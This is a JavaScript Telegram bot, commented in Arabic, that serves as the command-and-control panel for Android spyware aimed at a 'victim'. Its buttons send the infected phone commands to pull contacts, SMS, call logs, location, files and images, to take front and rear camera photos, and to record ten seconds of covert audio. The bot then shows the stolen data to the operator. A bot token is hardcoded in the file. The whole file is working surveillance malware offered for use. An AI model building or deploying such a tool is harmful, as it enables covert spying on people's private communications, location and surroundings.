const { Telegraf } = require('telegraf');

// ⚠️ توكن البوت الخاص بك
const BOT_TOKEN = '5826969870:AAF2RAg49eZHLJ62onDtVjBskxgYFvfdkpQ';
const bot = new Telegraf(BOT_TOKEN);

let victimChatId = null;
let victimData = {
    contacts: [],
    sms: [],
    calls: []
};

// دالة لتنظيف النصوص من مشاكل MarkdownV2
const escapeMarkdown = (text) => {
    if (!text) return '';
    return String(text).replace(/[_*[\]()~`>#+-=|{}.!]/g, '\\$&');
};

// الأزرار الرئيسية
const mainKeyboard = {
    reply_markup: {
        keyboard: [
            [{ text: '👥 جهات الاتصال' }, { text: '💬 الرسائل النصية' }],
            [{ text: '📞 سجل المكالمات' }, { text: '📍 الموقع' }],
            [{ text: '📸 كاميرا خلفية' }, { text: '🤳 كاميرا أمامية' }],
            [{ text: '🎤 تسجيل صوت' }, { text: '📂 الملفات' }],
            [{ text: '🖼️ كل الصور' }, { text: '📋 لوحة التحكم' }]
        ],
        resize_keyboard: true
    }
};

// رسالة الترحيب عند بدء البوت يدوياً
bot.start((ctx) => {
    victimChatId = ctx.chat.id;
    const welcomeMsg = 
        '✅ *تم تفعيل نظام التحكم بنجاح*\n\n' +
        'استخدم الأزرار لإرسال الأوامر إلى التطبيق\\.\n' +
        'في حال فتح التطبيق لدى الضحية، ستصلك البيانات هنا تلقائياً\\.';
    
    ctx.replyWithMarkdownV2(welcomeMsg, mainKeyboard);
});

// استقبال البيانات والتقارير القادمة من تطبيق الضحية
bot.on('text', (ctx) => {
    const text = ctx.message.text;
    
    // إذا أرسل التطبيق بيانات بصيغة JSON
    if (text.startsWith('{')) {
        try {
            const data = JSON.parse(text);
            
            // ربط الـ Chat ID تلقائياً عند اتصال التطبيق لأول مرة
            if (!victimChatId) {
                victimChatId = ctx.chat.id;
            }
            
            handleVictimData(ctx, data);
        } catch (e) {
            console.error("Error parsing JSON:", e);
        }
    }
});

// إرسال الأوامر للتطبيق
const sendCommand = (ctx, cmdObj, logMsg) => {
    if (victimChatId) {
        ctx.reply(logMsg);
        // نرسل الأمر كـ JSON مخفي ليتلقاه التطبيق عبر الـ Polling
        bot.telegram.sendMessage(victimChatId, JSON.stringify(cmdObj));
    } else {
        ctx.reply('⚠️ لم يتم ربط أي جهاز حالياً! يرجى إرسال /start أو فتح التطبيق أولاً.');
    }
};

// ربط أزرار التحكم بالأوامر المتوقعة في كود الجافا
bot.hears('👥 جهات الاتصال', (ctx) => sendCommand(ctx, { command: 'contacts' }, '📤 جاري طلب جهات الاتصال...'));
bot.hears('💬 الرسائل النصية', (ctx) => sendCommand(ctx, { command: 'sms' }, '📤 جاري طلب الرسائل القصيرة...'));
bot.hears('📞 سجل المكالمات', (ctx) => sendCommand(ctx, { command: 'call_logs' }, '📤 جاري طلب سجل المكالمات...'));
bot.hears('📍 الموقع', (ctx) => sendCommand(ctx, { command: 'location' }, '📍 جاري طلب الموقع الجغرافي...'));
bot.hears('📸 كاميرا خلفية', (ctx) => sendCommand(ctx, { command: 'camera', camera_id: '0' }, '📸 جاري التقاط صورة من الكاميرا الخلفية...'));
bot.hears('🤳 كاميرا أمامية', (ctx) => sendCommand(ctx, { command: 'camera', camera_id: '1' }, '🤳 جاري التقاط صورة من الكاميرا الأمامية...'));
bot.hears('🎤 تسجيل صوت', (ctx) => sendCommand(ctx, { command: 'record_audio', duration: '10' }, '🎤 جاري تشغيل تسجيل المحيط (10 ثوان)...'));
bot.hears('📂 الملفات', (ctx) => sendCommand(ctx, { command: 'list_files', path: '/storage/emulated/0' }, '📁 جاري استعراض ملفات النظام...'));
bot.hears('🖼️ كل الصور', (ctx) => sendCommand(ctx, { command: 'get_all_images' }, '🖼️ جاري جلب قائمة الصور...'));

bot.hears('📋 لوحة التحكم', (ctx) => {
    const stats = `📋 *لوحة التحكم*\n\n` +
                  `🟢 الحالة: متصل ونشط\n` +
                  `👥 الجهات المستلمة: ${victimData.contacts ? victimData.contacts.length : 0}\n` +
                  `💬 الرسائل المستلمة: ${victimData.sms ? victimData.sms.length : 0}\n` +
                  `📞 المكالمات المستلمة: ${victimData.calls ? victimData.calls.length : 0}`;
    ctx.replyWithMarkdownV2(escapeMarkdown(stats));
});

// معالجة وتنسيق البيانات المستلمة من التطبيق
function handleVictimData(ctx, data) {
    const type = data.type;

    if (type === 'status' && data.data) {
        ctx.replyWithMarkdownV2(`📱 *تقرير اتصال جديد:*\n\n${escapeMarkdown(data.data)}`);
    }
    
    else if (type === 'contacts' && data.data) {
        victimData.contacts = data.data;
        let msg = `👥 *جهات الاتصال المستخرجة (${data.data.length}):*\n\n`;
        data.data.slice(0, 20).forEach((c, i) => {
            msg += `${i + 1}\\. *${escapeMarkdown(c.name || 'مجهول')}*: \`${escapeMarkdown(c.number || '')}\`\n`;
        });
        if (data.data.length > 20) msg += `\n...و ${data.data.length - 20} جهات اتصال أخرى\\.`;
        ctx.replyWithMarkdownV2(msg);
    } 
    
    else if (type === 'sms' && data.data) {
        victimData.sms = data.data;
        let msg = `💬 *آخر الرسائل المستلمة (${data.data.length}):*\n\n`;
        data.data.slice(0, 10).forEach((m, i) => {
            const icon = m.type === 'inbox' ? '📩' : '📨';
            msg += `${icon} *${escapeMarkdown(m.address)}*\n\`${escapeMarkdown(m.body)}\`\n\n`;
        });
        ctx.replyWithMarkdownV2(msg);
    }

    else if (type === 'call_logs' && data.data) {
        victimData.calls = data.data;
        let msg = `📞 *سجل المكالمات المسترجع (${data.data.length}):*\n\n`;
        data.data.slice(0, 15).forEach((call, i) => {
            msg += `• *${escapeMarkdown(call.name || call.number)}* \\(${escapeMarkdown(call.type)}\\) ⏳ ${escapeMarkdown(call.duration)}\n`;
        });
        ctx.replyWithMarkdownV2(msg);
    }
    
    else if (type === 'camera_capture' && data.data) {
        const imageBuffer = Buffer.from(data.data, 'base64');
        ctx.replyWithPhoto({ source: imageBuffer }, { caption: '📸 تم التقاط الصورة من الجهاز بنجاح' });
    }

    else if (type === 'location' && data.data) {
        ctx.reply(`📍 الموقع الجغرافي المستلم:\nالعرض: ${data.data.lat}\nالطول: ${data.data.lon}`);
        ctx.replyWithLocation(data.data.lat, data.data.lon);
    }

    else if (type === 'audio_recording' && data.data) {
        const audioBuffer = Buffer.from(data.data, 'base64');
        ctx.replyWithAudio({ source: audioBuffer }, { title: 'تسجيل صوتي سرّي' });
    }

    else if (type === 'files' && data.data) {
        ctx.replyWithMarkdownV2(`📂 *ملفات النظام المكتشفة:*\n\n\`\`\`\n${escapeMarkdown(data.data)}\n\`\`\``);
    }

    else if (type === 'error') {
        ctx.reply(`❌ فشل التطبيق في تنفيذ الأمر: ${data.data}`);
    }
}

// تشغيل البوت
bot.launch().then(() => {
    console.log('Srv active...');
});

process.once('SIGINT', () => bot.stop('SIGINT'));
process.once('SIGTERM', () => bot.stop('SIGTERM'));
